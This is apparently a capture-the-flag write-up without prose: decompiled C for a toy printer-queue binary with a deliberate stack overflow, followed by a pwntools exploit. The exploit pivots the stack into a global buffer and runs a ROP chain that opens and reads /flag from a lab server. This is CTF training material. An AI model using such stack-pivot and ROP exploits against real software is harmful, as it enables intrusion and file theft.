
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  unsigned __int16 v4; // [rsp+Eh] [rbp-2h] BYREF

  setvbuf(stdin, 0LL, 2LL, 0LL);
  setvbuf(stdout, 0LL, 2LL, 0LL);
  alarm(30LL);
  puts("=== Self-Service Printer Queue ===");
  puts("[printer] Submit a two-byte little-endian print queue length.");
  puts("[printer] Send print queue data:");
  read_exact(&v4, 2LL);
  if ( v4 && v4 <= 0x400u )
  {
    read_exact(&print_queue, v4);
    puts("[printer] Print queue stored.");
    puts("[printer] Confirm the print job with a 40-byte ticket:");
    confirm_print_job();
    return 0;
  }
  else
  {
    puts("[printer] Invalid print queue length.");
    return 0;
  }
}

__int64 confirm_print_job()
{
  char v1[16]; // [rsp+0h] [rbp-10h] BYREF

  read_exact(v1, 40LL);
  return puts("[printer] Job confirmation accepted.");
}

__int64 __fastcall read_exact(__int64 a1, __int64 a2)
{
  __int64 result; // rax
  __int64 v4; // [rsp+10h] [rbp-10h]
  __int64 v5; // [rsp+18h] [rbp-8h]

  result = a1;
  v5 = a1;
  while ( a2 )
  {
    v4 = read(0LL, v5, a2);
    if ( v4 <= 0 )
      exit(1LL);
    v5 += v4;
    result = v4;
    a2 -= v4;
  }
  return result;
}
```





```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

# p=process('./d')
e=ELF('./d')
p=remote('172.21.45.114',52533)

rdi=0x0000000000432e48
rsi=0x0000000000402b86
# mov rdx, r12 ; mov rsi, r13 ; mov rdi, rbx ; call qword ptr [r14 + 0x78]
five_mov=0x0000000000405884
# pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
pop4_ret=0x0000000000477cc8
fopen64=0x43DE50
fgets=0x441A70
puts=0x404DD0
# mov rdx, rbx ; syscall
mov_rdx_rbx=0x000000000041f83b
rax=0x000000000042149b
rbx=0x0000000000471a77
syscall_ret=0x456429
ret=0x000000000040101a
rdx_leave_ret=0x000000000045db93
# 0x00000000004684fc : pop rdx ; xor eax, eax ; pop rbx ; pop r12 ; pop r13 ; pop rbp ; ret
rdx=0x00000000004684fc

PQ=0x4A9A80
path=PQ+0x00
mode=PQ+0x10
bss=0x4aa000-0x100
buf=bss

rsp_ret=0x0000000000460668
p.recvuntil(b'[printer] Send print queue data:')
rop_chain=b'/flag\x00'.ljust(0x10,b'\x00')+b'r\x00'.ljust(0x10,b'\x00')
rop_chain+=p64(rdi)+p64(PQ)+p64(rsi)+p64(0)+p64(rax)+p64(2)+p64(syscall_ret)+p64(ret)
rop_chain+=p64(rdi)+p64(3)+p64(rsi)+p64(buf)+p64(rdx)+p64(0x50) # 0x100
rop_chain+=p64(0)+p64(0)+p64(0)+p64(0)
rop_chain+=p64(syscall_ret)
rop_chain+=p64(rdi)+p64(buf)+p64(puts)

p.send(p16(len(rop_chain)))
p.send(rop_chain)
# gdb.attach(p)
payload=cyclic(0x10)+p64(0)+p64(rsp_ret)+p64(PQ+0x20)
p.send(payload)

p.interactive()

```